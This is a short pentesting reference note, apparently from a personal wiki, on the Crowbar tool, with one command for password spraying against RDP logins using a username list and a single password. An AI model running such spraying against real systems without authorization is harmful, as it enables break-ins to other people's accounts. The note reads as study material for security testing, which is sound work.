- Login brute-force tool, notably good for RDP/VNC (protocols Hydra handles less reliably)
```bash
crowbar -b rdp -s <ip>/32 -U usernames.txt -c 'single-password'
```
- `-b` = protocol module, `-c` = single password to spray across the userlist
See [[Attacking RDP]]